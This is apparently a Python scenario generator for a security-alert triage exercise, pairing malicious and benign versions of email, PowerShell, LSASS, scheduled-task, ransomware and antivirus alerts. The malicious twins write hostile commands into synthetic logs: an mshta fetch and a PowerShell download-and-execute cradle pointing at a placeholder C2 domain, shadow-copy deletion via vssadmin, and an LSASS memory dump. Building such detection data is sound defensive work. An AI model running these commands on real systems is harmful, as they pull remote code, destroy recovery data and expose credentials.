"""Email and endpoint detectors, each with a malicious and a benign twin.

Every builder fills the card fields (``entities``, ``observable``,
``snippet``) from the same template for both twins. Only the evidence behind
the card differs.
"""

from __future__ import annotations

from models import AlertSeverity, IndicatorType, LogSource, ResponseActionType
from scenarios.base import BaseScenario
from scenarios.catalog.core import BTP, FP, Actors, Finding, Rule, intel, log, noisy_intel, plausible_domain

R = ResponseActionType

_ATTACHMENTS = ["Invoice_{n}.docm", "PO_{n}.xlsm", "Remittance_{n}.pdf.exe", "Statement_{n}.zip", "Contract_{n}.docm"]
_SENDER_LOCAL = ["billing", "accounts", "invoices", "ap", "noreply", "payments"]


# ---------------------------------------------------------------------------
# EMAIL_ATTACHMENT — inbound mail with an active-content attachment
# ---------------------------------------------------------------------------


def _email_attachment(s: BaseScenario, a: Actors, f: Finding, mal: bool) -> None:
    attachment = s.rng.choice(_ATTACHMENTS).format(n=s.rng.randint(1000, 9999))
    file_hash = s._sha256()
    sender_domain = a.attacker_domain if mal else plausible_domain(s)
    sender = f"{s.rng.choice(_SENDER_LOCAL)}@{sender_domain}"
    sender_ip = a.attacker_ip if mal else s._public_ip()
    t = f.hours_ago
    f.entities = {
        "email": [sender],
        "domain": [sender_domain],
        "ip": [sender_ip],
        "file_hash": [file_hash],
        "user": [a.user],
    }
    f.observable = f"message from {sender} to {a.user} carried attachment '{attachment}' with active content."
    f.snippet = {"FROM": sender, "TO": f"{a.user}@acmecorp.com", "ATTACHMENT": attachment, "SHA256": file_hash[:16]}
    f.relevant_sources = [LogSource.EMAIL_GATEWAY, LogSource.ENDPOINT, LogSource.DNS]

    auth = "fail" if mal else "pass"
    if mal and s.rng.random() < 0.3:
        auth = "pass"  # attacker-owned domain with valid SPF: auth results alone don't decide
    f.add_log(
        log(
            s,
            LogSource.EMAIL_GATEWAY,
            "email_received",
            t + 0.3,
            f"MTA from={sender} to={a.user}@acmecorp.com relay={sender_ip} spf={auth} dkim={auth} "
            f"attachment={attachment} sha256={file_hash} verdict=deliver",
            src_ip=sender_ip,
            user=a.user,
            action="delivered",
            details={"from": sender, "spf": auth, "dkim": auth, "attachment": attachment, "first_contact": mal},
        )
    )
    if mal:
        child = s.rng.choice(
            [
                "powershell.exe -nop -w hidden -enc JABjAD0A...",
                "rundll32.exe %TEMP%\\upd.dll,Start",
                "mshta.exe http://" + a.c2_domain + "/p",
            ]
        )
        f.add_log(
            log(
                s,
                LogSource.ENDPOINT,
                "process_created",
                t + 0.05,
                f"Sysmon EventID=1 Host={a.host} User={a.user} ParentImage=WINWORD.EXE Image={child.split()[0]} CommandLine={child}",
                hostname=a.host,
                user=a.user,
                action="execute",
                details={"parent": "WINWORD.EXE", "command_line": child, "sha256": file_hash},
            )
        )
        f.add_log(
            log(
                s,
                LogSource.DNS,
                "dns_query",
                t,
                f"zeek dns query={a.c2_domain} qtype=A answer={a.c2_ip} src={a.host_ip}",
                src_ip=a.host_ip,
                hostname=a.host,
                details={"query": a.c2_domain, "answer": a.c2_ip},
            )
        )
        intel(
            s,
            f,
            file_hash,
            IndicatorType.FILE_HASH,
            True,
            "malware",
            ["dropper"],
            malware=["QakBot"],
            known=s.rng.random() < 0.6,
        )
        intel(
            s,
            f,
            sender_domain,
            IndicatorType.DOMAIN,
            True,
            "phishing",
            ["newly-registered"],
            whois="Registered 4 days ago via privacy proxy.",
            known=s.rng.random() < 0.7,
        )
        f.user_facts[a.user] = ["Opened an attachment from an external sender seen for the first time"]
        f.techniques = ["T1566.001", "T1204.002"]
        f.responses = [R.QUARANTINE_FILE, R.BLOCK_DOMAIN, R.ISOLATE_ENDPOINT]
    else:
        f.add_log(
            log(
                s,
                LogSource.ENDPOINT,
                "file_opened",
                t + 0.1,
                f"Office ProtectedView Host={a.host} User={a.user} File={attachment} macros=blocked child_processes=0",
                hostname=a.host,
                user=a.user,
                action="open",
                details={"protected_view": True, "child_processes": 0, "sandbox_verdict": "clean"},
            )
        )
        intel(s, f, file_hash, IndicatorType.FILE_HASH, False, tags=["sandbox-clean"], known=s.rng.random() < 0.5)
        intel(
            s,
            f,
            sender_domain,
            IndicatorType.DOMAIN,
            False,
            tags=["established-sender"],
            whois="Registered 9 years ago; matches vendor master record.",
        )
        if s.rng.random() < 0.35:
            noisy_intel(s, f, sender_ip, IndicatorType.IP)
        f.user_facts[a.user] = [
            f"Has corresponded with {sender_domain} on 30+ prior invoices (vendor master: active supplier)"
        ]


EMAIL_ATTACHMENT = Rule(
    "EMAIL_ACTIVE_ATTACHMENT",
    "Inbound Email with Active-Content Attachment",
    "Email Security Gateway",
    AlertSeverity.HIGH,
    "email",
    FP,
    _email_attachment,
)


# ---------------------------------------------------------------------------
# EMAIL_URL_CLICK — user clicked a link in an inbound mail
# ---------------------------------------------------------------------------


def _email_click(s: BaseScenario, a: Actors, f: Finding, mal: bool) -> None:
    domain = a.attacker_domain if mal else plausible_domain(s)
    url = f"https://{domain}/{s.rng.choice(['login', 'auth', 'verify', 'sso'])}?id={s.rng.randint(10000, 99999)}"
    sender = f"{s.rng.choice(['it-support', 'helpdesk', 'noreply', 'hr'])}@{domain}"
    t = f.hours_ago
    f.entities = {"url": [url], "domain": [domain], "email": [sender], "user": [a.user]}
    f.observable = f"{a.user} clicked {url} from a message sent by {sender}."
    f.snippet = {"USER": a.user, "URL": url, "ACTION": "click"}
    f.relevant_sources = [LogSource.PROXY, LogSource.EMAIL_GATEWAY, LogSource.AUTH]
    f.add_log(
        log(
            s,
            LogSource.PROXY,
            "http_request",
            t,
            f"proxy user={a.user} POST {url} 200 bytes_out={s.rng.randint(300, 900)} category=uncategorized",
            user=a.user,
            src_ip=a.host_ip,
            action="allowed",
            details={"url": url, "method": "POST"},
        )
    )
    if mal:
        f.add_log(
            log(
                s,
                LogSource.AUTH,
                "logon_success",
                t - 0.4,
                f"AzureAD SignIn user={a.user} ip={a.attacker_ip} app=Office365 mfa=satisfied_by_push device=unregistered",
                user=a.user,
                src_ip=a.attacker_ip,
                action="success",
                details={"device": "unregistered", "new_ip": True},
            )
        )
        intel(s, f, domain, IndicatorType.DOMAIN, True, "phishing", ["credential-harvest"], known=s.rng.random() < 0.6)
        f.techniques = ["T1566.002", "T1078"]
        f.responses = [R.RESET_PASSWORD, R.REVOKE_SESSIONS, R.BLOCK_DOMAIN]
    else:
        f.add_log(
            log(
                s,
                LogSource.EMAIL_GATEWAY,
                "email_received",
                t + 0.5,
                f"MTA from={sender} to={a.user}@acmecorp.com relay=allowlisted-sim-platform spf=pass header=X-PhishSim-Campaign:Q{s.rng.randint(1, 4)}",
                user=a.user,
                action="delivered",
                details={"allowlist": "security-awareness-platform", "campaign_header": True},
            )
        )
        intel(
            s,
            f,
            domain,
            IndicatorType.DOMAIN,
            False,
            tags=["security-awareness-vendor"],
            whois="Registered to a security awareness training vendor.",
        )
        f.user_facts[a.user] = ["Enrolled in quarterly security-awareness phishing simulation (ticket SEC-AWR)"]


EMAIL_URL_CLICK = Rule(
    "EMAIL_URL_CLICK",
    "User Clicked Link in Inbound Email",
    "Email Security Gateway",
    AlertSeverity.MEDIUM,
    "email",
    BTP,
    _email_click,
)


# ---------------------------------------------------------------------------
# EDR_ENCODED_PS — encoded PowerShell command line
# ---------------------------------------------------------------------------


def _encoded_ps(s: BaseScenario, a: Actors, f: Finding, mal: bool) -> None:
    blob = "".join(s.rng.choices("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789", k=24))
    cmd = f"powershell.exe -NoProfile -EncodedCommand {blob}..."
    t = f.hours_ago
    f.entities = {"hostname": [a.host], "user": [a.user]}
    f.observable = f"powershell.exe on {a.host} ran with an encoded command line ({len(blob) * 40} bytes decoded)."
    f.snippet = {"HOST": a.host, "USER": a.user, "IMAGE": "powershell.exe", "ARGS": "-EncodedCommand"}
    f.relevant_sources = [LogSource.ENDPOINT, LogSource.DNS, LogSource.FIREWALL]
    if mal:
        parent = s.rng.choice(["WINWORD.EXE", "EXCEL.EXE", "mshta.exe", "wscript.exe"])
        f.add_log(
            log(
                s,
                LogSource.ENDPOINT,
                "process_created",
                t,
                f"Sysmon EventID=1 Host={a.host} User={a.user} ParentImage={parent} Image=powershell.exe CommandLine={cmd} Signed=n/a",
                hostname=a.host,
                user=a.user,
                action="execute",
                details={
                    "parent": parent,
                    "decoded": f"IEX (New-Object Net.WebClient).DownloadString('http://{a.c2_domain}/a')",
                },
            )
        )
        f.add_log(
            log(
                s,
                LogSource.FIREWALL,
                "outbound_connection",
                t - 0.02,
                f"zeek conn {a.host_ip} -> {a.c2_ip}:80 tcp http orig_bytes=412 resp_bytes={s.rng.randint(90000, 300000)}",
                src_ip=a.host_ip,
                dst_ip=a.c2_ip,
                action="allowed",
                details={"dst_port": 80},
            )
        )
        f.add_log(
            log(
                s,
                LogSource.DNS,
                "dns_query",
                t - 0.01,
                f"zeek dns query={a.c2_domain} answer={a.c2_ip} src={a.host_ip}",
                src_ip=a.host_ip,
                details={"query": a.c2_domain},
            )
        )
        f.entities["domain"] = [a.c2_domain]
        intel(s, f, a.c2_domain, IndicatorType.DOMAIN, True, "c2", ["stager"], known=s.rng.random() < 0.5)
        f.techniques = ["T1059.001", "T1027", "T1105"]
        f.responses = [R.ISOLATE_ENDPOINT, R.BLOCK_DOMAIN]
    else:
        parent = s.rng.choice(["CcmExec.exe", "IntuneManagementExtension.exe", "svchost.exe"])
        f.add_log(
            log(
                s,
                LogSource.ENDPOINT,
                "process_created",
                t,
                f"Sysmon EventID=1 Host={a.host} User=SYSTEM ParentImage={parent} Image=powershell.exe CommandLine={cmd} "
                f"ScriptSigner='AcmeCorp IT Code Signing'",
                hostname=a.host,
                user="SYSTEM",
                action="execute",
                details={
                    "parent": parent,
                    "decoded": "Get-WmiObject Win32_QuickFixEngineering | Export-Csv C:\\ProgramData\\inv.csv",
                    "deployment": f"Config baseline 'Patch inventory' pushed to {s.rng.randint(800, 2400)} devices",
                },
            )
        )
        f.asset_facts[a.host] = "Managed by endpoint-management agent; nightly inventory scripts deployed fleet-wide"


EDR_ENCODED_PS = Rule(
    "EDR_PS_ENCODED",
    "Encoded PowerShell Command Executed",
    "EDR",
    AlertSeverity.HIGH,
    "endpoint",
    BTP,
    _encoded_ps,
)


# ---------------------------------------------------------------------------
# EDR_LSASS — process opened LSASS memory
# ---------------------------------------------------------------------------


def _lsass(s: BaseScenario, a: Actors, f: Finding, mal: bool) -> None:
    proc = s.rng.choice(["procdump64.exe", "rundll32.exe", "taskmgr.exe"])
    t = f.hours_ago
    f.entities = {"hostname": [a.host], "user": [a.user if mal else a.admin]}
    f.observable = f"{proc} on {a.host} opened lsass.exe with PROCESS_VM_READ access."
    f.snippet = {"HOST": a.host, "SOURCE_IMAGE": proc, "TARGET": "lsass.exe", "ACCESS": "0x1010"}
    f.relevant_sources = [LogSource.ENDPOINT, LogSource.AUTH]
    if mal:
        path = s.rng.choice(["C:\\Users\\Public\\", "C:\\Windows\\Temp\\", "C:\\ProgramData\\"])
        f.add_log(
            log(
                s,
                LogSource.ENDPOINT,
                "process_access",
                t,
                f"Sysmon EventID=10 Host={a.host} SourceImage={path}{proc} TargetImage=lsass.exe GrantedAccess=0x1010 User={a.user} Signed=false",
                hostname=a.host,
                user=a.user,
                action="access",
                details={"path": path + proc, "signed": False},
            )
        )
        f.add_log(
            log(
                s,
                LogSource.AUTH,
                "logon_explicit",
                t - 0.3,
                f"EventID=4648 SubjectUserName={a.user} TargetUserName={a.admin} TargetServerName={a.server} Process=rundll32.exe",
                user=a.admin,
                hostname=a.host,
                action="success",
                details={"target_server": a.server, "explicit_credentials": True},
            )
        )
        f.techniques = ["T1003.001"]
        f.responses = [R.ISOLATE_ENDPOINT, R.RESET_PASSWORD, R.DISABLE_ACCOUNT]
    else:
        ticket = f"CHG-{s.rng.randint(1000, 9999)}"
        f.add_log(
            log(
                s,
                LogSource.ENDPOINT,
                "process_access",
                t,
                f"Sysmon EventID=10 Host={a.host} SourceImage=C:\\Tools\\Sysinternals\\{proc} TargetImage=lsass.exe GrantedAccess=0x1010 "
                f"User={a.admin} Signed=true Signer='Microsoft Corporation' Dump=C:\\CrashDumps\\lsass.dmp",
                hostname=a.host,
                user=a.admin,
                action="access",
                details={"signed": True, "dump_path": "C:\\CrashDumps"},
            )
        )
        f.user_facts[a.admin] = [
            f"Assigned change {ticket}: collect LSASS crash dump on {a.host} for vendor support case"
        ]
        f.asset_facts[a.host] = f"Open vendor support case: repeated LSASS crashes ({ticket})"


EDR_LSASS = Rule(
    "EDR_LSASS_ACCESS",
    "Process Accessed LSASS Memory",
    "EDR",
    AlertSeverity.CRITICAL,
    "endpoint",
    BTP,
    _lsass,
)


# ---------------------------------------------------------------------------
# EDR_SCHTASK — new scheduled task
# ---------------------------------------------------------------------------


def _schtask(s: BaseScenario, a: Actors, f: Finding, mal: bool) -> None:
    name = s.rng.choice(
        ["UpdateCheck", "OneDriveStandaloneUpdate", "GoogleUpdateTaskUser", "AdobeAcrobatUpdate", "SyncHelper"]
    )
    t = f.hours_ago
    f.entities = {"hostname": [a.host], "user": [a.user]}
    f.observable = f"scheduled task '{name}' was registered on {a.host} under {a.user}."
    f.snippet = {"HOST": a.host, "TASK": name, "TRIGGER": "daily"}
    f.relevant_sources = [LogSource.ENDPOINT, LogSource.FIREWALL]
    if mal:
        action = f"C:\\Users\\{a.user}\\AppData\\Roaming\\{name}.exe"
        f.add_log(
            log(
                s,
                LogSource.ENDPOINT,
                "scheduled_task_created",
                t,
                f"EventID=4698 Host={a.host} TaskName=\\{name} Action={action} Author={a.user} Signed=false",
                hostname=a.host,
                user=a.user,
                action="create",
                details={"task_action": action, "signed": False},
            )
        )
        f.add_log(
            log(
                s,
                LogSource.FIREWALL,
                "outbound_connection",
                t - 0.5,
                f"zeek conn {a.host_ip} -> {a.c2_ip}:443 tcp ssl ja3=e7d705a3286e19ea42f587b344ee6865 interval=300s",
                src_ip=a.host_ip,
                dst_ip=a.c2_ip,
                action="allowed",
                details={"beacon_interval_s": 300},
            )
        )
        f.entities["ip"] = [a.c2_ip]
        intel(s, f, a.c2_ip, IndicatorType.IP, True, "c2", ["beacon"], known=s.rng.random() < 0.5)
        f.techniques = ["T1053.005"]
        f.responses = [R.ISOLATE_ENDPOINT, R.BLOCK_IP]
    else:
        action = f"C:\\Program Files (x86)\\{name.replace('Update', '')}\\Update\\updater.exe /c"
        f.add_log(
            log(
                s,
                LogSource.ENDPOINT,
                "scheduled_task_created",
                t,
                f"EventID=4698 Host={a.host} TaskName=\\{name} Action={action} Author={a.user} Signed=true Signer='{name[:6]} LLC'",
                hostname=a.host,
                user=a.user,
                action="create",
                details={"task_action": action, "signed": True, "installer": "Software Center package"},
            )
        )


EDR_SCHTASK = Rule(
    "EDR_SCHTASK_NEW",
    "Scheduled Task Created",
    "EDR",
    AlertSeverity.MEDIUM,
    "endpoint",
    FP,
    _schtask,
)


# ---------------------------------------------------------------------------
# EDR_MASS_MODIFY — high-rate file modification (ransomware vs backup/sync)
# ---------------------------------------------------------------------------


def _mass_modify(s: BaseScenario, a: Actors, f: Finding, mal: bool) -> None:
    count = s.rng.randint(1500, 6000)
    proc = s.rng.choice(["svchost32.exe", "msiexec.exe", "backupagent.exe", "OneDrive.exe"])
    file_hash = s._sha256()
    t = f.hours_ago
    f.entities = {"hostname": [a.host], "user": [a.user], "file_hash": [file_hash]}
    f.observable = f"{proc} modified {count} files on {a.host} within 5 minutes."
    f.snippet = {"HOST": a.host, "PROC": proc, "FILES_MODIFIED": str(count), "WINDOW": "300s"}
    f.relevant_sources = [LogSource.ENDPOINT, LogSource.FIREWALL]
    if mal:
        ext = s.rng.choice([".lockbit", ".royal", ".akira", ".crypt"])
        f.add_log(
            log(
                s,
                LogSource.ENDPOINT,
                "file_rename_burst",
                t,
                f"Sysmon EventID=11 Host={a.host} Image={proc} TargetFilename=D:\\Shares\\Finance\\*.xlsx{ext} count={count}",
                hostname=a.host,
                user=a.user,
                action="write",
                details={"new_extension": ext, "sha256": file_hash},
            )
        )
        f.add_log(
            log(
                s,
                LogSource.ENDPOINT,
                "process_created",
                t + 0.05,
                f"Sysmon EventID=1 Host={a.host} Image=vssadmin.exe CommandLine='vssadmin delete shadows /all /quiet' ParentImage={proc}",
                hostname=a.host,
                user=a.user,
                action="execute",
                details={"command_line": "vssadmin delete shadows /all /quiet"},
            )
        )
        f.add_log(
            log(
                s,
                LogSource.ENDPOINT,
                "file_created",
                t - 0.02,
                f"Sysmon EventID=11 Host={a.host} TargetFilename=C:\\Users\\{a.user}\\Desktop\\README_RESTORE.txt",
                hostname=a.host,
                user=a.user,
                action="write",
                details={"filename": "README_RESTORE.txt"},
            )
        )
        intel(s, f, file_hash, IndicatorType.FILE_HASH, True, "ransomware", ["ransomware"], known=s.rng.random() < 0.5)
        f.techniques = ["T1486", "T1490"]
        f.responses = [R.ISOLATE_ENDPOINT, R.QUARANTINE_FILE, R.DISABLE_ACCOUNT]
    else:
        f.add_log(
            log(
                s,
                LogSource.ENDPOINT,
                "file_write_burst",
                t,
                f"Sysmon EventID=11 Host={a.host} Image={proc} TargetFilename=E:\\Backup\\{a.host}\\*.vhdx.part count={count} Signed=true",
                hostname=a.host,
                user="svc_backup",
                action="write",
                details={"destination": "E:\\Backup", "signed": True, "originals_unchanged": True},
            )
        )
        intel(
            s, f, file_hash, IndicatorType.FILE_HASH, False, tags=["signed", "known-good"], known=s.rng.random() < 0.7
        )
        f.asset_facts[a.host] = "Enrolled in nightly backup policy BK-STD-02 (window 01:00-03:00)"


EDR_MASS_MODIFY = Rule(
    "EDR_MASS_FILE_MOD",
    "High-Rate File Modification",
    "EDR",
    AlertSeverity.HIGH,
    "endpoint",
    BTP,
    _mass_modify,
)


# ---------------------------------------------------------------------------
# AV_DETECTION — antivirus detection
# ---------------------------------------------------------------------------


def _av(s: BaseScenario, a: Actors, f: Finding, mal: bool) -> None:
    name = s.rng.choice(
        ["Trojan:Win32/Wacatac.B!ml", "HackTool:Win32/Keygen", "Trojan:Script/Wacatac.H!ml", "PUA:Win32/Presenoker"]
    )
    file_hash = s._sha256()
    fname = s.rng.choice(["setup.exe", "tool.ps1", "helper.js", "build.exe", "update.exe"])
    t = f.hours_ago
    f.entities = {"hostname": [a.host], "user": [a.user], "file_hash": [file_hash]}
    f.observable = f"antivirus flagged {fname} on {a.host} as {name}."
    f.snippet = {"HOST": a.host, "FILE": fname, "DETECTION": name, "SHA256": file_hash[:16]}
    f.relevant_sources = [LogSource.ENDPOINT, LogSource.FIREWALL]
    if mal:
        f.add_log(
            log(
                s,
                LogSource.ENDPOINT,
                "process_created",
                t + 0.2,
                f"Sysmon EventID=1 Host={a.host} User={a.user} Image=C:\\Users\\{a.user}\\Downloads\\{fname} ran BEFORE quarantine; child=cmd.exe /c whoami /all",
                hostname=a.host,
                user=a.user,
                action="execute",
                details={"executed_before_quarantine": True},
            )
        )
        f.add_log(
            log(
                s,
                LogSource.FIREWALL,
                "outbound_connection",
                t + 0.15,
                f"zeek conn {a.host_ip} -> {a.c2_ip}:8443 tcp ssl self_signed_cert=true",
                src_ip=a.host_ip,
                dst_ip=a.c2_ip,
                action="allowed",
                details={"dst_port": 8443},
            )
        )
        f.entities["ip"] = [a.c2_ip]
        intel(s, f, file_hash, IndicatorType.FILE_HASH, True, "malware", ["loader"], known=s.rng.random() < 0.6)
        f.techniques = ["T1204.002", "T1105"]
        f.responses = [R.ISOLATE_ENDPOINT, R.QUARANTINE_FILE, R.BLOCK_IP]
    else:
        f.add_log(
            log(
                s,
                LogSource.ENDPOINT,
                "av_quarantine",
                t,
                f"Defender EventID=1117 Host={a.host} File=C:\\dev\\{fname} Action=Quarantine Executed=false Source=git clone",
                hostname=a.host,
                user=a.user,
                action="quarantine",
                details={"executed": False, "origin": "internal git repository"},
            )
        )
        intel(
            s,
            f,
            file_hash,
            IndicatorType.FILE_HASH,
            False,
            tags=["internal-build", "low-prevalence"],
            known=s.rng.random() < 0.6,
        )
        f.user_facts[a.user] = ["Software engineer; builds internal tooling locally"]


AV_DETECTION = Rule(
    "AV_DETECTION",
    "Antivirus Detection on Host",
    "Endpoint Protection",
    AlertSeverity.MEDIUM,
    "endpoint",
    FP,
    _av,
)
